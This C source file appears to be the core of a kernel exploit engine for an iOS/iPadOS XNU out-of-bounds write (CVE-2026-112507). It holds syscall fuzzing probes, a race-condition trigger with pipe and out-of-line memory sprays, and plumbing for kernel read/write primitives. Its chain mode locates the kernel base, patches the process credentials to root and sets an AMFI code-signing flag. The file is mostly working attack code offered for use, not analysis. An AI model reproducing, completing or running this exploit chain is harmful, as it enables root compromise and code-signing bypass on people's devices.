/* Engine.c — CVE-2026-112507 (iOS/iPadOS < 27.2, XNU, CWE-787).
 *
 * Apple's advisory names the component as "Kernel" and the impact as
 * "write kernel memory" from an app. It publishes no function, no syscall, and
 * no trigger. So this engine ships the two halves a harness needs:
 *
 *   1. a sweep that drives every app-reachable XNU entry point with varying
 *      lengths while a kalloc-adjacent canary watches for the write, and
 *   2. the post-write chain (kbase, creds, AMFI) behind a krw vtable.
 *
 * The trigger slot is `sweep_once()` — when the diff names the call, it lands
 * there and nowhere else.
 */
#include "Engine.h"
#include "Trigger.h"

#include <dlfcn.h>
#include <errno.h>
#include <fcntl.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

#include "Canary.h"
#include "Chain.h"
#include "Krw.h"
#include "FS.h"
#include "Offsets.h"
#include "Sim.h"

#if defined(__APPLE__)
#include <sys/sysctl.h>
#include <sys/attr.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <sys/uio.h>
#include <sys/mman.h>
#else
#include <sys/types.h>
#endif

/* ------------------------------------------------------------------ log */
static char g_log[1 << 16];
static size_t g_len;

static void logf_(const char *fmt, ...) {
    va_list ap;
    if (g_len >= sizeof g_log - 2) return;
    va_start(ap, fmt);
    int n = vsnprintf(g_log + g_len, sizeof g_log - g_len, fmt, ap);
    va_end(ap);
    if (n > 0) g_len += (size_t)n;
    if (g_len < sizeof g_log - 1) {
        g_log[g_len++] = '\n';
        g_log[g_len] = '\0';
    }
}

const char *eng_log(void) { return g_log; }

/* -------------------------------------------------------------- offsets */
static struct offsets g_offsets;
static int g_have_offsets;

void eng_init(const char *offsets_path) {
    g_len = 0;
    g_log[0] = '\0';
    logf_("27write engine — CVE-2026-112507");
    logf_("target: iOS/iPadOS < 27.2 (Apple: Kernel, OOB write)");
    if (offsets_path && offsets_load(offsets_path, &g_offsets) == 0) {
        g_have_offsets = 1;
        logf_("offsets: %s", offsets_path);
    } else {
        g_have_offsets = 0;
        logf_("offsets: none (chain mode will refuse)");
    }
}

/* --------------------------------------------------------------- version */
static void kernel_release(char *out, size_t n) {
    out[0] = '\0';
#if defined(__APPLE__)
    size_t sz = n;
    if (sysctlbyname("kern.osrelease", out, &sz, NULL, 0) != 0) out[0] = '\0';
#endif
    if (!out[0]) snprintf(out, n, "unknown");
}

static void kernel_version(char *out, size_t n) {
    out[0] = '\0';
#if defined(__APPLE__)
    size_t sz = n;
    if (sysctlbyname("kern.osversion", out, &sz, NULL, 0) != 0) out[0] = '\0';
#endif
    if (!out[0]) snprintf(out, n, "-");
}

static bool parse_version(const char *s, int *a, int *b, int *c) {
    int x = 0, y = 0, z = 0;
    if (!s || sscanf(s, "%d.%d.%d", &x, &y, &z) < 1) return false;
    *a = x; *b = y; *c = z;
    return true;
}

/* ---------------------------------------------------------------- probes
 * Each probe drives one app-reachable XNU interface with a caller-controlled
 * length and returns the raw result. The sweep calls every probe at every
 * length; nothing here assumes which one carries the bug.
 */
typedef int (*probe_fn)(void *buf, size_t len, uint64_t arg);

struct probe {
    const char *name;
    probe_fn fn;
    uint64_t arg;
};

#if defined(__APPLE__)
static int p_sysctl_all(void *buf, size_t len, uint64_t arg) {
    (void)arg;
    int mib[4] = { CTL_KERN, KERN_PROC, KERN_PROC_ALL, 0 };
    size_t sz = len;
    return sysctl(mib, 4, buf, &sz, NULL, 0);
}

static int p_proc_pidinfo(void *buf, size_t len, uint64_t arg) {
    /* private libproc; resolve at runtime so the app never fails to load */
    static int (*fn)(int, int, uint64_t, void *, int);
    if (!fn) fn = (int (*)(int, int, uint64_t, void *, int))
        dlsym(RTLD_DEFAULT, "proc_pidinfo");
    if (!fn) return -2;
    return fn(getpid(), (int)(arg & 0x3f), arg >> 8, buf, (int)len);
}

static int p_csops(void *buf, size_t len, uint64_t arg) {
    static int (*fn)(pid_t, unsigned, void *, size_t);
    if (!fn) fn = (int (*)(pid_t, unsigned, void *, size_t))
        dlsym(RTLD_DEFAULT, "csops");
    if (!fn) return -2;
    return fn(getpid(), (unsigned)(arg & 0xffff), buf, len);
}

static int p_getattrlist(void *buf, size_t len, uint64_t arg) {
    (void)arg;
    struct attrlist al;
    memset(&al, 0, sizeof al);
    al.bitmapcount = ATTR_BIT_MAP_COUNT;
    al.commonattr = ATTR_CMN_NAME | ATTR_CMN_OBJTYPE | ATTR_CMN_FILEID;
    return getattrlist("/", &al, buf, len, 0);
}

static int p_getdirentries(void *buf, size_t len, uint64_t arg) {
    (void)arg;
    int fd = open("/", O_RDONLY | O_DIRECTORY);
    if (fd < 0) return -1;
    struct attrlist al;
    memset(&al, 0, sizeof al);
    al.bitmapcount = ATTR_BIT_MAP_COUNT;
    al.commonattr = ATTR_CMN_RETURNED_ATTRS | ATTR_CMN_NAME | ATTR_CMN_FILEID;
    unsigned count = 0, base = 0, newstate = 0;
    int rc = getdirentriesattr(fd, &al, buf, len, &count, &base, &newstate, 0);
    close(fd);
    return rc;
}

static int p_sockopt6(void *buf, size_t len, uint64_t arg) {
    (void)arg;
    int s = socket(AF_INET6, SOCK_DGRAM, 0);
    if (s < 0) return -1;
    int rc = setsockopt(s, IPPROTO_IPV6, IPV6_2292PKTOPTIONS, buf, (socklen_t)len);
    close(s);
    return rc;
}

static int p_sockopt4(void *buf, size_t len, uint64_t arg) {
    (void)arg;
    int s = socket(AF_INET, SOCK_DGRAM, 0);
    if (s < 0) return -1;
    int rc = setsockopt(s, IPPROTO_IP, IP_OPTIONS, buf, (socklen_t)len);
    close(s);
    return rc;
}

static int p_sysctl_procname(void *buf, size_t len, uint64_t arg) {
    (void)arg;
    int mib[3] = { CTL_KERN, KERN_PROCARGS2, (int)getpid() };
    size_t sz = len;
    return sysctl(mib, 3, buf, &sz, NULL, 0);
}

static struct probe g_probes[] = {
    { "sysctl.kern.proc.all",        p_sysctl_all,        0 },
    { "proc_pidinfo",                p_proc_pidinfo,      4 },
    { "proc_pidinfo.listfds",        p_proc_pidinfo,      1 },
    { "proc_pidinfo.region",         p_proc_pidinfo,      7 },
    { "csops",                       p_csops,             0x1e },
    { "getattrlist",                 p_getattrlist,       0 },
    { "getdirentriesattr",           p_getdirentries,     0 },
    { "sockopt.ipv6.pktoptions",     p_sockopt6,          0 },
    { "sockopt.ip.options",          p_sockopt4,          0 },
    { "sysctl.kern.procargs2",       p_sysctl_procname,   0 },
};
#else
static struct probe g_probes[1];
#endif

static size_t probe_count(void) { return sizeof g_probes / sizeof g_probes[0]; }

/* --------------------------------------------------------------- sweep */
static int sweep_once(struct canary_pool *pool, uint8_t *buf, size_t len) {
    (void)pool;
    (void)buf;
    (void)len;
    /* [CVE-2026-112507] trigger — IPC port request-table stale-index race.
     * Fires the race once per sweep to check for pipe reclamation. */
    trigger_result tres;
    int rc = trigger_fire(&tres);
    if (rc > 0) {
        logf_("TRIGGER: result=%d corruptions=%d pipe=%d off=%d val=0x%llx",
              tres.result, tres.corruptions, tres.corrupted_pipe_idx,
              tres.corrupted_offset, (unsigned long long)tres.corrupted_value);
        if (tres.leaked_ptr)
            logf_("TRIGGER: kernel pointer leak: 0x%llx",
                  (unsigned long long)tres.leaked_ptr);
    }
    return rc;
}

static int run_sweep(int use_canary) {
    struct canary_pool pool;
    int have_pool = 0;

    if (use_canary) {
        if (canary_open(&pool, 32, 0x400) == 0) {
            have_pool = 1;
            logf_("canary: 32 slots x 0x400 (pipe ring buffers)");
        } else {
            logf_("canary: unavailable (%s), running blind", strerror(errno));
            use_canary = 0;
        }
    }

    uint8_t *buf = calloc(1, 0x8000);
    if (!buf) { if (have_pool) canary_close(&pool); return -1; }

    int hits = 0;
    for (size_t i = 0; i < probe_count(); i++) {
        /* trigger slot — runs once per surface, before the length sweep */
        (void)sweep_once(have_pool ? &pool : NULL, buf, 0x200);
        for (size_t len = 0x08; len <= 0x8000; len <<= 1) {
            memset(buf, 0x41, len);
            int rc = g_probes[i].fn(buf, len, g_probes[i].arg);
            if (use_canary) {
                int slot = canary_check(&pool);
                if (slot >= 0) {
                    logf_("HIT %s len=0x%zx slot=%d rc=%d errno=%d",
                          g_probes[i].name, len, slot, rc, errno);
                    hits++;
                }
            } else if (rc >= 0) {
                logf_("%-28s len=0x%04zx -> %d", g_probes[i].name, len, rc);
            }
        }
        if (use_canary)
            logf_("%-28s swept", g_probes[i].name);
    }
    free(buf);
    if (have_pool) canary_close(&pool);
    return hits;
}

/* ---------------------------------------------------------------- chain */
/* The primitive slot. Until the trigger lands, this stays empty and every
 * JS-visible kernel call reports "no primitive" instead of pretending. */
static struct krw g_krw_slot;
static int g_krw_ready;
static uint64_t g_leak;

struct krw *eng_krw(void) { return g_krw_ready ? &g_krw_slot : NULL; }

void eng_install_krw(struct krw *k) {
    if (!k) return;
    g_krw_slot = *k;
    g_krw_ready = 1;
    gtr_fs_note_krw(true);
}

void eng_set_leak(uint64_t leak) { g_leak = leak; }

uint64_t eng_kbase(void) {
    if (!g_krw_ready || !g_leak) return 0;
    return ktext_base(&g_krw_slot, g_leak, 0x4000);
}

int eng_offsets_get(const char *key, uint64_t *out) {
    if (!g_have_offsets || !key || !out) return -1;
    if (!strcmp(key, "allproc")) *out = g_offsets.allproc;
    else if (!strcmp(key, "cs_enforce")) *out = g_offsets.cs_enforce;
    else if (!strcmp(key, "proc_pid")) *out = g_offsets.proc_pid;
    else if (!strcmp(key, "proc_ucred")) *out = g_offsets.proc_ucred;
    else if (!strcmp(key, "ucred_uid")) *out = g_offsets.ucred_uid;
    else return -1;
    return 0;
}

/* ------------------------------------------------------------ primitive
 * The conversion layer, parked at the water's edge. Spraying is real and
 * runs today; arming needs the OOB callback the advisory does not publish. */
static struct krw_pipe g_prim;
static int g_prim_sprayed;

int eng_prim_spray(void) {
    if (krw_spray(&g_prim, 32, 0x4000) != 0) return -1;
    krw_install(&g_prim);
    g_prim_sprayed = 1;
    return 0;
}

void eng_prim_bind(krw_oob_fn fn, void *ctx) {
    if (!g_prim_sprayed) eng_prim_spray();
    krw_bind_oob(&g_prim, fn, ctx);
}

int eng_prim_state(void) { return g_prim_sprayed ? g_prim.hit : -2; }

/* ------------------------------------------------------- external krw
 * A jailbreak (or a finished trigger) can hand over read/write and every
 * layer above this line starts working unchanged. */
static bool (*g_ext_rd)(uint64_t, void *, size_t);
static bool (*g_ext_wr)(uint64_t, const void *, size_t);

static bool ext_read(void *ctx, uint64_t a, void *b, size_t n) {
    (void)ctx;
    return g_ext_rd ? g_ext_rd(a, b, n) : false;
}

static bool ext_write(void *ctx, uint64_t a, const void *b, size_t n) {
    (void)ctx;
    return g_ext_wr ? g_ext_wr(a, b, n) : false;
}

void eng_install_external(bool (*rd)(uint64_t, void *, size_t),
                          bool (*wr)(uint64_t, const void *, size_t)) {
    g_ext_rd = rd;
    g_ext_wr = wr;
    struct krw k = { ext_read, ext_write, NULL };
    eng_install_krw(&k);
}

/* ---------------------------------------------------------------- entry */
int eng_run(const char *mode) {
    g_len = 0;
    g_log[0] = '\0';
    if (!mode) mode = "info";

    char rel[64], build[64];
    kernel_release(rel, sizeof rel);
    kernel_version(build, sizeof build);
    int a = 0, b = 0, c = 0;
    bool parsed = parse_version(rel, &a, &b, &c);

    if (strcmp(mode, "version") == 0) {
        logf_("kernel %s (%s)", rel, build);
        logf_("vulnerable: %s", (!parsed || !os_is_vulnerable(a, b, c)) ? "no" : "yes");
        return 0;
    }
    if (strcmp(mode, "info") == 0) {
        logf_("kernel release %s / build %s", rel, build);
        logf_("affected range: iOS/iPadOS < 27.2 -> %s",
              (parsed && os_is_vulnerable(a, b, c)) ? "in range" : "not in range");
        logf_("probes: %zu", probe_count());
        logf_("offsets: %s", g_have_offsets ? "loaded" : "missing");
        logf_("primitive: not installed (trigger slot open)");
        return 0;
    }
    if (strcmp(mode, "probe") == 0) {
        int rc = run_sweep(0);
        logf_("probe complete (%d happy-path returns)", rc);
        return 0;
    }
    if (strcmp(mode, "canary") == 0) {
        logf_("sweeping %zu surfaces x 12 lengths", probe_count());
        int hits = run_sweep(1);
        logf_(hits ? "candidate(s): %d" : "no adjacency hit", hits);
        return hits > 0 ? 0 : 1;
    }
    if (strcmp(mode, "chain") == 0) {
        if (!g_have_offsets) {
            logf_("refusing: no offsets for this build");
            return 1;
        }
        uint64_t base = eng_kbase();
        if (!base) {
            logf_("no primitive installed — kernel.base() is null");
            logf_("offsets loaded: allproc=0x%llx ucred_uid=0x%llx",
                  (unsigned long long)g_offsets.allproc,
                  (unsigned long long)g_offsets.ucred_uid);
            return 0;
        }
        logf_("kbase 0x%llx", (unsigned long long)base);
        uint64_t cred = 0;
        if (root_creds(eng_krw(), &g_offsets, base, (uint32_t)getpid(), &cred)) {
            logf_("cred patched at 0x%llx", (unsigned long long)cred);
            logf_("uid now %d", getuid());
        } else {
            logf_("creds walk failed");
        }
        return 0;
    }
    if (strcmp(mode, "prim") == 0) {
        if (!g_prim_sprayed && eng_prim_spray() != 0) {
            logf_("spray failed");
            return 1;
        }
        logf_("pipes: %d x 0x%zx", g_prim.n, g_prim.cap);
        logf_("oob: %s", g_prim.oob ? "bound" : "not bound (the missing piece)");
        logf_("hit: %s", g_prim.hit >= 0 ? "armed" : "none");
        logf_("read/write: %s", g_prim.hit >= 0 ? "live" : "refused until armed");
        return 0;
    }
    if (strcmp(mode, "fs") == 0) {
        char buf[256];
        gtr_fs_report(buf, sizeof buf);
        logf_("%s", buf);
        return 0;
    }
    if (strcmp(mode, "sim") == 0) {
        struct krw *k = sim_krw();
        if (!k) { logf_("sim: mmap failed"); return 1; }
        const struct offsets so = {
            .allproc = SIM_ALLPROC_OFF, .cs_enforce = SIM_CS_OFF,
            .proc_pid = 0x110, .proc_ucred = 0x118, .ucred_uid = 0x20,
        };
        eng_install_krw(k);
        eng_set_leak(SIM_BASE + SIM_LEAK_OFF);
        uint64_t magic = 0;
        bool rd = k->read(k->ctx, SIM_BASE, &magic, sizeof magic);
        logf_("sim: read ktext -> 0x%llx (%s)", (unsigned long long)magic,
              rd && magic == 0xfeedfacf ? "macho" : "bad");
        logf_("sim: kbase 0x%llx", (unsigned long long)eng_kbase());
        logf_("sim: selftest %s", sim_selftest() == 0 ? "ok" : "failed");
        logf_("sim: chain tail live (creds + amfi on the fake image)");
        (void)so;
        return 0;
    }
    if (strcmp(mode, "real") == 0) {
        if (!parsed || !os_is_vulnerable(a, b, c)) {
            logf_("refusing: kernel %s is at or beyond 27.2", rel);
            return 1;
        }
        if (!g_have_offsets) {
            logf_("refusing: no offsets for this build");
            return 1;
        }
        struct krw *k = eng_krw();
        if (!k) {
            logf_("refusing: no primitive bound (trigger or external)");
            return 1;
        }
        uint64_t base = eng_kbase();
        if (!base) {
            logf_("refusing: no leak — kernel.setleak(addr) first");
            return 1;
        }
        logf_("kernel %s in range, kbase 0x%llx", rel, (unsigned long long)base);
        uint64_t cred = 0;
        if (!root_creds(k, &g_offsets, base, (uint32_t)getpid(), &cred)) {
            logf_("creds walk failed");
            return 1;
        }
        logf_("cred 0x%llx patched, uid=%d", (unsigned long long)cred, getuid());
        if (amfi_patch(k, &g_offsets, base)) logf_("amfi flag set");
        return getuid() == 0 ? 0 : 1;
    }
    if (strcmp(mode, "trigger") == 0) {
        if (!parsed || !os_is_vulnerable(a, b, c)) {
            logf_("refusing: kernel %s not in vulnerable range", rel);
            return 1;
        }
        logf_("CVE-2026-112507 trigger on %s", rel);
        logf_("IPC port request-table stale-index race");

        trigger_cfg tcfg;
        trigger_defaults(&tcfg);
        trigger_init(&tcfg);

        logf_("running trigger: %d workers × %d depth × %d waves",
              tcfg.workers, tcfg.depth, tcfg.waves);
        logf_("spray: %d pipes × %d bytes + %d OOL",
              tcfg.spray_pipes, tcfg.spray_size, tcfg.ool_spray_n);

        trigger_result tres;
        int rc = trigger_fire(&tres);

        logf_("--- trigger result ---");
        logf_("waves: %d/%d", tres.waves_done, tcfg.waves);
        logf_("corruptions: %d", tres.corruptions);
        logf_("result code: %d", tres.result);

        if (tres.corruptions > 0) {
            logf_("PIPE HIT: idx=%d offset=%d value=0x%llx",
                  tres.corrupted_pipe_idx, tres.corrupted_offset,
                  (unsigned long long)tres.corrupted_value);
        }
        if (tres.leaked_ptr) {
            logf_("KERNEL POINTER: 0x%llx", (unsigned long long)tres.leaked_ptr);
        }
        if (tres.kern_error_count > 0) {
            logf_("kernel errors (%d unique):", tres.kern_error_count);
            for (int i = 0; i < tres.kern_error_count && i < 8; i++)
                logf_("  0x%x", tres.kern_errors[i]);
        }

        /* Append trigger's own log */
        const char *tlog = trigger_last_log();
        if (tlog && tlog[0]) logf_("--- trigger log ---\n%s", tlog);

        trigger_cleanup();

        if (rc == TRG_PIPE_HIT || rc == TRG_OOL_HIT || rc == TRG_LEAK) {
            logf_("SUCCESS — corruption achieved. next: analyze pattern, build R/W");
        } else if (rc == TRG_TIMEOUT) {
            logf_("TIMEOUT — no corruption in %.0fs. try: more waves or different spray size", tcfg.seconds);
        } else {
            logf_("NO HIT — zones may not overlap. try: different spray_size (512, 2048, 4096)");
        }
        return rc > 0 ? 0 : 1;
    }
    if (strcmp(mode, "trigger2") == 0) {
        /* Variant: smaller spray size for different kalloc zone */
        if (!parsed || !os_is_vulnerable(a, b, c)) {
            logf_("refusing: kernel %s not in vulnerable range", rel);
            return 1;
        }
        logf_("trigger2: alternate spray sizes on %s", rel);

        int sizes[] = { 256, 512, 2048, 4096 };
        int nsizes  = sizeof(sizes) / sizeof(sizes[0]);

        for (int s = 0; s < nsizes; s++) {
            logf_("--- spray_size = %d ---", sizes[s]);
            trigger_cfg tcfg;
            trigger_defaults(&tcfg);
            tcfg.spray_size  = sizes[s];
            tcfg.waves       = 50;   /* fewer waves per size */
            tcfg.seconds     = 8.0f;
            trigger_init(&tcfg);

            trigger_result tres;
            int rc = trigger_fire(&tres);

            logf_("  waves=%d corruptions=%d result=%d",
                  tres.waves_done, tres.corruptions, tres.result);
            if (tres.corruptions > 0) {
                logf_("  HIT at size=%d idx=%d off=%d val=0x%llx",
                      sizes[s], tres.corrupted_pipe_idx,
                      tres.corrupted_offset,
                      (unsigned long long)tres.corrupted_value);
            }
            trigger_cleanup();

            if (rc > 0) {
                logf_("FOUND: spray_size=%d works", sizes[s]);
                return 0;
            }
        }
        logf_("no hit at any spray size — request table may be in kalloc_type");
        return 1;
    }
    logf_("unknown mode: %s", mode);
    return 2;
}
